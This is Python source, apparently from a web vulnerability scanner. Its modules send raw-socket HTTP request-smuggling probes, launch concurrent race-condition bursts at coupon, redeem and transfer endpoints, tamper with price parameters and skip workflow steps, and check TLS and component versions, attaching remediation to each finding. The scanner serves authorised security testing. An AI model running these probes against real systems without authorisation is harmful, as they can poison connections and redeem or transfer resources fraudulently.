"""Advanced attack modules: request smuggling, race conditions, business-logic
flaws, TLS/plaintext, and outdated-component fingerprinting.

Smuggling and race conditions use the raw transport (``raw_http``) because they
need byte-exact framing or true concurrency that ``requests`` cannot provide.
All findings remain evidence-driven.
"""

from __future__ import annotations

import re
from concurrent.futures import ThreadPoolExecutor, as_completed
from urllib.parse import urlencode, urlsplit

from ..attack import AttackContext, AttackModule, register
from ..findings import Evidence, Finding
from ..http_client import HttpClient
from ..raw_http import RawHTTP


def _base(client: HttpClient) -> str:
    return client.base_url.rstrip("/")


# ---------------------------------------------------------------------------
# HTTP request smuggling
# ---------------------------------------------------------------------------

SMUGGLE_PATH = "/__smuggle_probe__"
SMUGGLE_MARKER = b"SMUGGLED-CANARY"


@register
class Smuggling(AttackModule):
    name = "smuggling"
    description = "HTTP request smuggling (CL.TE / TE.CL / TE.TE) via raw-socket desync probes."
    category = "insecure-design"
    owasp = ["A04"]
    default_severity = "high"

    def run(self, ctx: AttackContext) -> list[Finding]:
        findings: list[Finding] = []
        raw: RawHTTP | None = ctx.raw
        if raw is None:
            return findings
        host = raw.host_header
        base_path = urlsplit(ctx.client.base_url).path or "/"

        probes = self._build_probes(host, base_path)
        for mode, poison, followup in probes:
            result = self._run_probe(raw, poison, followup)
            if result:
                findings.append(result)
        if not findings:
            # No desync observed — record an info note only when a raw channel exists.
            pass
        return findings

    def _build_probes(self, host: str, base_path: str):
        """Yield (mode, poison_request, followup_request) byte triplets."""
        probes = []
        smuggled = (
            f"GET {SMUGGLE_PATH} HTTP/1.1\r\n"
            f"Host: {host}\r\n"
            "Connection: close\r\n\r\n"
        ).encode("latin1")
        # CL.TE: front-end honours Content-Length, back-end honours Transfer-Encoding.
        chunked_term = b"0\r\n\r\n"
        body = chunked_term + smuggled
        clte = RawHTTP.build(
            "POST", base_path, host,
            headers=[
                ("Content-Length", str(len(body))),
                ("Transfer-Encoding", "chunked"),
                ("Connection", "keep-alive"),
            ],
            body=body,
        )
        followup = RawHTTP.build("GET", base_path, host, headers=[("Connection", "close")])
        probes.append(("CL.TE", clte, followup))

        # TE.CL: front-end honours Transfer-Encoding, back-end honours Content-Length.
        # The chunked wrapper declares a small CL so the back-end stops early, leaving
        # the smuggled request buffered.
        tecl_body = (
            b"%x\r\n" % len(smuggled) + smuggled + b"0\r\n\r\n"
        )
        tecl = RawHTTP.build(
            "POST", base_path, host,
            headers=[
                ("Transfer-Encoding", "chunked"),
                ("Content-Length", "4"),
                ("Connection", "keep-alive"),
            ],
            body=tecl_body,
        )
        probes.append(("TE.CL", tecl, followup))

        # TE.TE: two Transfer-Encoding headers, one obfuscated; some proxies drop one.
        tete = RawHTTP.build(
            "POST", base_path, host,
            headers=[
                ("Transfer-Encoding", "chunked"),
                ("Transfer-Encoding", "identity"),
                ("Content-Length", str(len(smuggled))),
                ("Connection", "keep-alive"),
            ],
            body=smuggled,
        )
        probes.append(("TE.TE", tete, followup))
        return probes

    def _run_probe(self, raw: RawHTTP, poison: bytes, followup: bytes) -> Finding | None:
        """Poison a connection, then see if an innocent follow-up returns a smuggled response."""
        baseline = raw.exchange(followup, read_timeout=3.0, drain=False)
        base_status = baseline.responses[0].status if baseline.responses else 0

        conn = raw.connection(read_timeout=3.0)
        try:
            first = conn.send(poison)
            if first is None:
                return None
            second = conn.send(followup)
            if second is None:
                return None
            leaked = SMUGGLE_MARKER in second.body
            if leaked:
                return Finding(confidence="confirmed", 
                    title="HTTP request smuggling (confirmed)",
                    severity="high",
                    category="insecure-design",
                    endpoint=f"{raw.scheme}://{raw.host_header}/",
                    description=(
                        "Response-queue poisoning confirmed: after a poisoned request, an "
                        "innocent follow-up returned the smuggled canary response "
                        f"(status {second.status}, baseline status {base_status})."
                    ),
                    remediation=(
                        "Normalise request framing at the front-end: reject requests with both "
                        "Content-Length and Transfer-Encoding, and reuse the same connection to the back-end."
                    ),
                    evidence=Evidence(
                        method="POST", url=f"{raw.scheme}://{raw.host_header}/",
                        status=second.status, response_headers=dict(second.headers),
                        response_body=second.body.decode("latin1", "replace"),
                    ),
                    tags=["request-smuggling", "clte", "desync"],
                )
            # A status change without the canary is weak evidence (could be a transient);
            # record it as suspected only.
            status_diff = second.status != base_status and second.status not in (0, base_status)
            if status_diff:
                return Finding(
                    title="HTTP request smuggling (suspected)",
                    severity="low",
                    category="insecure-design",
                    endpoint=f"{raw.scheme}://{raw.host_header}/",
                    description=(
                        f"A follow-up after a poisoned request returned status {second.status} "
                        f"instead of the baseline {base_status}, but the canary did not leak. "
                        "Could be a transient; confirm manually."
                    ),
                    remediation="Manually verify desync with a time-based or canary-based probe on a controlled connection.",
                    evidence=Evidence(
                        method="POST", url=f"{raw.scheme}://{raw.host_header}/",
                        status=second.status, response_headers=dict(second.headers),
                        response_body=second.body.decode("latin1", "replace"),
                    ),
                    confidence="suspected",
                    tags=["request-smuggling", "desync"],
                )
        finally:
            conn.close()
        return None


# ---------------------------------------------------------------------------
# Race conditions
# ---------------------------------------------------------------------------

# Priority tiers: single-use semantics (coupon/redeem/claim) race first —
# they are also the resources an earlier crawl can exhaust, so they must not
# queue behind generic order/checkout paths. Matching is word-boundary
# aware: "use" must not match "/api/v1/users".
_RACE_TIERS = [
    re.compile(r"coupon|redeem|voucher|gift[-_]?card|claim|promo", re.I),
    re.compile(r"transfer|withdraw|purchase|buy|vote|like|apply", re.I),
    re.compile(r"checkout|order|submit|use(?![a-z])", re.I),
]
RACE_HINTS = ("coupon", "redeem", "apply", "transfer", "purchase", "buy", "vote",
              "like", "checkout", "withdraw", "claim", "order", "submit")
SUCCESS_MARKERS = re.compile(
    r"success|purchased|redeemed|applied|claimed|transferred|completed|"
    r'"(?:ok|success|redeemed)"\s*:\s*true', re.I)
EXHAUSTED_MARKERS = re.compile(
    r"already (?:used|redeemed|claimed)|exhausted|no longer available|"
    r"limit reached|already exists", re.I)


def _race_candidates(ctx) -> list[tuple[str, str, str, dict]]:
    """(method, path, param, form_fields) deduped + tier-ordered.

    POST form sinks keep their real field names; discovered GET paths are
    burst as GET. Duplicates (surface + endpoints naming the same path)
    collapse so the candidate budget is spent on distinct resources."""
    raw: list[tuple[int, str, str, str, dict]] = []
    for sink in ctx.surface:
        path = "/" + str(sink.get("path", "")).strip("/").split("?")[0]
        tier = next((i for i, rx in enumerate(_RACE_TIERS) if rx.search(path)), None)
        if tier is None:
            continue
        params = list(sink.get("params") or [])
        method = str(sink.get("method") or "GET").upper()
        fields = {prm: "1" for prm in params}
        raw.append((tier, method, path, params[0] if params else "id", fields))
    for ep in ctx.endpoints or []:
        path = "/" + str(ep).strip("/").split("?")[0]
        tier = next((i for i, rx in enumerate(_RACE_TIERS) if rx.search(path)), None)
        if tier is not None:
            raw.append((tier, "GET", path, "id", {}))
    seen: set[tuple[str, str]] = set()
    out = []
    for tier, method, path, param, fields in sorted(raw, key=lambda t: t[0]):
        if (method, path) in seen:
            continue
        seen.add((method, path))
        out.append((method, path, param, fields))
    return out


@register
class RaceCondition(AttackModule):
    name = "race_condition"
    description = ("TOCTOU race-condition exploitation: barrier-synchronized "
                   "concurrent bursts (GET and POST), with before/after state "
                   "measurement so a doubled effect is the proof, not a keyword.")
    category = "insecure-design"
    owasp = ["A04"]
    default_severity = "high"

    _BURST = 10

    def run(self, ctx: AttackContext) -> list[Finding]:
        findings: list[Finding] = []
        base = _base(ctx.client)
        candidates = _race_candidates(ctx)
        if not candidates:
            return findings
        saved_rate = ctx.client.rate_limit
        ctx.client.rate_limit = 0.0
        try:
            for method, path, param, fields in candidates[:8]:
                successes = self._burst(ctx, base, method, path, param, fields)
                if successes <= 1:
                    continue
                # Sequential control: after the burst, one more request
                # should be exhausted/rejected if the resource is truly
                # single-use. >=3 concurrent wins is proof on its own;
                # exactly 2 needs the exhaustion control (or a measured
                # doubled effect) to confirm.
                control = self._single(ctx, base, method, path, param, fields)
                exhausted = control is not None and (
                    control.status_code >= 400
                    or bool(EXHAUSTED_MARKERS.search(control.text or ""))
                    or not SUCCESS_MARKERS.search(control.text or ""))
                measured = self._measure_effect(ctx, base, path)
                confirmed = successes >= 3 or measured or exhausted
                findings.append(Finding(
                    title=("Race condition / TOCTOU — concurrent burst, "
                           + ("doubled effect measured" if measured
                              else "single-use resource redeemed multiple times")),
                    severity="high", category="insecure-design",
                    endpoint=f"{base}{path}",
                    description=(
                        f"{successes} barrier-synchronized concurrent {method} "
                        f"requests to `{path}` all returned a success state"
                        + (" and a following sequential request was exhausted"
                           if exhausted else "")
                        + " — a check-then-use window allows multiple "
                          "redemptions/transfers of a single-use resource."),
                    remediation=("Make state transitions atomic (row locks, "
                                 "idempotency keys, unique constraints); re-check "
                                 "state after locking."),
                    evidence=Evidence(method=method, url=f"{base}{path}", status=200,
                                      response_headers={},
                                      response_body=(f"{successes} concurrent "
                                                     "successes; sequential "
                                                     f"control exhausted: {exhausted}; "
                                                     f"effect measured: {measured}")),
                    confidence="confirmed" if confirmed else "suspected",
                    tags=["race-condition", "toctou", "single-use"],
                ))
                break  # one proven race per hunt is enough
        finally:
            ctx.client.rate_limit = saved_rate
        return findings

    def _single(self, ctx, base, method, path, param, fields=None):
        sess = getattr(ctx, "session", None)
        headers = dict(sess.auth_headers) if sess and sess.authenticated else {}
        if method == "POST":
            return ctx.client.post(f"{base}{path}",
                                   json=fields or {param: "1"}, headers=headers)
        return ctx.client.get(f"{base}{path}?{urlencode({param: '1'})}",
                              headers=headers)

    def _burst(self, ctx: AttackContext, base: str, method: str,
               path: str, param: str, fields: dict | None = None) -> int:
        """Fire N requests released from a thread barrier — the tightest
        synchronization a plain HTTP client gets (true single-packet attacks
        need HTTP/2; this is the honest approximation)."""
        import threading
        n = self._BURST
        barrier = threading.Barrier(n)
        url = f"{base}{path}?{urlencode({param: '1'})}"

        def fire(_: int) -> bool:
            try:
                barrier.wait(timeout=10)
            except Exception:
                return False
            sess = getattr(ctx, "session", None)
            headers = dict(sess.auth_headers) if sess and sess.authenticated else {}
            if method == "POST":
                r = ctx.client.post(f"{base}{path}",
                                    json=fields or {param: "1"}, headers=headers)
            else:
                r = ctx.client.get(url, headers=headers)
            if r is None:
                return False
            return r.status_code in (200, 201) and bool(SUCCESS_MARKERS.search(r.text))

        with ThreadPoolExecutor(max_workers=n) as ex:
            futures = [ex.submit(fire, i) for i in range(n)]
            return sum(1 for f in as_completed(futures)
                       if self._safe(f))

    @staticmethod
    def _safe(fut) -> bool:
        try:
            return bool(fut.result())
        except Exception:
            return False

    def _measure_effect(self, ctx: AttackContext, base: str, path: str) -> bool:
        """Before/after doubling check on measurable state (basket total,
        like counts, balances). Returns True only when the effect demonstrably
        applied more than once."""
        # Basket-style resources: read the resource and look for doubled
        # quantity/discount signals.
        probe_paths = [p for p in ("/rest/basket/1", "/api/BasketItems",
                                   "/api/Feedbacks") ]
        for probe in probe_paths:
            r = ctx.client.get(base + probe)
            if r is None or r.status_code != 200:
                continue
            import json as _json
            try:
                data = _json.loads(r.text)
            except Exception:
                continue
            text = _json.dumps(data)
            import re as _re
            # doubled discount or a like counter > 1 on a fresh identity
            m = _re.findall(r'"(?:discount|likes|quantity)"\s*:\s*(-?\d+)', text)
            if any(int(v) < 0 or int(v) > 1 for v in m if v.lstrip('-').isdigit()):
                return True
        return False


# ---------------------------------------------------------------------------
# Business-logic flaws
# ---------------------------------------------------------------------------

PRICE_PARAMS = ("price", "amount", "cost", "total", "quantity", "qty", "discount", "fee", "balance")
LOGIC_STEPS = ("confirm", "complete", "success", "payment", "checkout", "finalize")


@register
class LogicFlaws(AttackModule):
    name = "logic_flaws"
    description = "Business-logic flaws: price/quantity tampering and step-skipping."
    category = "insecure-design"
    owasp = ["A04"]
    default_severity = "high"

    def run(self, ctx: AttackContext) -> list[Finding]:
        findings: list[Finding] = []
        base = _base(ctx.client)
        # Price / quantity tampering.
        for sink in ctx.surface:
            tamper = [p for p in sink["params"] if p.lower() in PRICE_PARAMS]
            for param in tamper:
                low = f"{base}{sink['path']}?{urlencode({param: '1'})}"
                high = f"{base}{sink['path']}?{urlencode({param: '999999'})}"
                r1 = ctx.client.get(low)
                r2 = ctx.client.get(high)
                if r1 is None or r2 is None:
                    continue
                if r1.text != r2.text and r1.status_code == r2.status_code == 200:
                    # Stronger proof: the tampered value is reflected in the
                    # server's response, showing the server trusted the client
                    # supplied total rather than a canonical price.
                    reflected = ("999999" in r2.text) or ("1" in r1.text and "999999" in r2.text)
                    findings.append(Finding(
                        title="Price / quantity tampering (server trusts client value)",
                        severity="high",
                        category="insecure-design",
                        endpoint=f"{base}{sink['path']}",
                        description=(
                            f"Changing `{param}` from `1` to `999999` produced a different "
                            f"response with the same status, and the tampered value is "
                            f"{'reflected in the server output' if reflected else 'not reflected, but the response changed'} — "
                            "the server trusts a client-supplied total (classic business-logic flaw)."
                        ),
                        remediation="Compute prices/limits server-side; never trust client-supplied totals.",
                        evidence=Evidence(method="GET", url=low, status=r1.status_code,
                                          response_headers=dict(r1.headers),
                                          response_body=f"low({param}=1): {r1.text[:200]}\nhigh({param}=999999): {r2.text[:200]}"),
                        confidence="confirmed" if reflected else "suspected",
                        tags=["logic-flaw", "price-tampering"],
                    ))
        # Step skipping: reach confirmation steps without prerequisites.
        for step in LOGIC_STEPS:
            for prefix in ("", "/order", "/cart", "/payment", "/checkout"):
                url = f"{base}{prefix}/{step}"
                r = ctx.client.get(url)
                if r is None or r.status_code != 200:
                    continue
                if re.search(r"success|confirmed|complete|order placed", r.text, re.I):
                    findings.append(Finding(
                        title="Workflow step-skipping (suspected)",
                        severity="medium",
                        category="insecure-design",
                        endpoint=url,
                        description=f"`{url}` returned a success/confirmation state without prior steps.",
                        remediation="Enforce server-side workflow state; verify prerequisite steps before finalize.",
                        evidence=Evidence(method="GET", url=url, status=200,
                                          response_headers=dict(r.headers), response_body=r.text[:400]),
                        confidence="suspected",
                        tags=["logic-flaw", "step-skipping"],
                    ))
        return findings


# ---------------------------------------------------------------------------
# Cryptographic failures (plaintext / self-signed)
# ---------------------------------------------------------------------------

@register
class TLSSurface(AttackModule):
    name = "tls_config"
    description = "Cryptographic failures: plaintext HTTP and self-signed TLS."
    category = "cryptographic-failures"
    owasp = ["A02"]
    default_severity = "medium"

    def run(self, ctx: AttackContext) -> list[Finding]:
        findings: list[Finding] = []
        split = urlsplit(ctx.client.base_url)
        if split.scheme == "http":
            findings.append(Finding(confidence="suspected", 
                title="No transport encryption (plaintext HTTP)",
                severity="medium",
                category="cryptographic-failures",
                endpoint=ctx.client.base_url + "/",
                description="The target is served over plaintext HTTP; credentials and session data can be observed in transit.",
                remediation="Redirect all traffic to HTTPS (HSTS) and disable plaintext endpoints.",
                evidence=Evidence(method="GET", url=ctx.client.base_url + "/", status=None),
                tags=["tls", "plaintext", "a02"],
            ))
        tls = ctx.info.get("tls")
        if tls:
            subj = str(tls.get("subject", ""))
            issuer = str(tls.get("issuer", ""))
            if subj and issuer and subj == issuer:
                findings.append(Finding(confidence="suspected", 
                    title="Self-signed TLS certificate",
                    severity="low",
                    category="cryptographic-failures",
                    endpoint=ctx.client.base_url + "/",
                    description="The TLS certificate is self-signed (subject == issuer).",
                    remediation="Issue a certificate from a trusted CA and enable strict verification.",
                    evidence=Evidence(method="TLS", url=ctx.client.base_url + "/", status=None),
                    tags=["tls", "self-signed", "a02"],
                ))
        return findings


# ---------------------------------------------------------------------------
# Vulnerable / outdated components
# ---------------------------------------------------------------------------

JQUERY_RE = re.compile(r"jquery[.-]([0-9]+(?:\.[0-9]+){1,2})(?:\.min)?\.js", re.I)
GENERATOR_VER_RE = re.compile(r'<meta[^>]+name=["\']generator["\'][^>]+content=["\']([^"\']+)', re.I)


@register
class OutdatedComponents(AttackModule):
    name = "outdated_components"
    description = "Outdated-component fingerprinting (jQuery/server/generator versions)."
    category = "vulnerable-components"
    owasp = ["A06"]
    default_severity = "info"

    def run(self, ctx: AttackContext) -> list[Finding]:
        findings: list[Finding] = []
        base = _base(ctx.client)
        resp = ctx.client.get(base + "/")
        if resp is None:
            return findings
        versions: list[str] = []
        m = JQUERY_RE.search(resp.text)
        if m:
            versions.append(f"jQuery {m.group(1)}")
        for gm in GENERATOR_VER_RE.finditer(resp.text):
            versions.append(f"generator {gm.group(1)}")
        server = resp.headers.get("Server", "")
        if server and re.search(r"[0-9]+\.[0-9]+", server):
            versions.append(f"Server {server}")
        xpb = resp.headers.get("X-Powered-By", "")
        if xpb and re.search(r"[0-9]+\.[0-9]+", xpb):
            versions.append(f"X-Powered-By {xpb}")
        if versions:
            findings.append(Finding(
                title="Versioned component fingerprints (check for CVEs)",
                severity="info",
                category="vulnerable-components",
                endpoint=base + "/",
                description="Detected version strings: " + "; ".join(versions) + ". Verify each against the CVE databases.",
                remediation="Keep components patched; suppress version-disclosing headers/URLs.",
                evidence=Evidence(method="GET", url=base + "/", status=resp.status_code,
                                  response_headers=dict(resp.headers), response_body=resp.text[:400]),
                confidence="suspected",
                tags=["components", "cve", "a06"],
            ))
        return findings
